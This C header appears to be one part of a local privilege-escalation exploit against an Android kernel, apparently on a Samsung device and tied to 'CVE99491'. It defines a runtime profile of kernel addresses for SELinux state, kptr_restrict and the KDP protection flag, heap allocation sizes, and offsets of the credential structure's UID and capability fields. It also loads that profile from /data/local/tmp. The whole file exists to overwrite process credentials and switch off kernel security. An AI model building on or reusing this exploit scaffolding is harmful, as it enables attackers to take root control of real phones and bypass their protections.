#ifndef S26U_RUNTIME_H
#define S26U_RUNTIME_H
#include "s26u_constants.h"
#include "s26u_profile.h"

/* Map legacy macro names to runtime-selected profile. */
#define SITE_SLIDE_INPUT   (g_prof.site_slide_input)
#define SITE_CRED          (g_prof.site_cred)
#define SITE_PARANOID      (g_prof.site_paranoid)
#define ADDR_SELINUX_STATE (g_prof.addr_selinux_state)
#define ADDR_KPTR_RESTRICT (g_prof.addr_kptr_restrict)
#define ADDR_KDP_ENABLE    (g_prof.addr_kdp_enable)
#define ADDR_CREDS_HASH    (g_prof.addr_creds_hash)
#define INPUT_DEV_REQ      (g_prof.input_dev_req)
#define INPUT_DEV_ALLOC    (g_prof.input_dev_alloc)
#define CRED_REQ           (g_prof.cred_req)
#define CRED_ALLOC         (g_prof.cred_alloc)
#define SIGNAL_STRUCT_SIZE (g_prof.signal_struct_size)
#define DEV_EVBIT          (g_prof.dev_evbit)
#define DEV_SWBIT          (g_prof.dev_swbit)
#define DEV_SWSTATE        (g_prof.dev_swstate)
#define DEV_NUM            (g_prof.dev_num)
#define DEV_MAX            (g_prof.dev_max)
#define DEV_VALS           (g_prof.dev_vals)
#define CRED_UID           (g_prof.cred_uid)
#define CRED_EUID          (g_prof.cred_euid)
#define CRED_FSUID         (g_prof.cred_fsuid)
#define CRED_CAP_INH       (g_prof.cred_cap_inh)
#define CRED_CAP_PRM       (g_prof.cred_cap_prm)
#define CRED_CAP_EFF       (g_prof.cred_cap_eff)
#define CRED_CAP_BSET      (g_prof.cred_cap_bset)
#define CRED_CAP_AMB       (g_prof.cred_cap_amb)

static inline void s26u_profile_init(void) {
    if (g_s26u_profile_ready) return;
    g_s26u_profile_ready = 1;
    s26u_profile_set_defaults();
    const char *p = getenv("CVE99491_PROFILE");
    const char *candidates[] = { p, "/data/local/tmp/cve99491/profile.txt", "./profile.txt", NULL };
    int loaded = 0;
    for (int i = 0; candidates[i]; i++) {
        if (!candidates[i] || !candidates[i][0]) continue;
        if (s26u_profile_load(candidates[i]) == 0) {
            printf("[*] profile loaded: %s\n", candidates[i]);
            printf("[*] profile release: %s\n", g_prof.release[0] ? g_prof.release : "(default)");
            loaded = 1;
            break;
        }
    }
    if (!loaded) {
        printf("[*] profile: using compiled defaults (%s)\n", g_prof.release);
    }
}

#endif
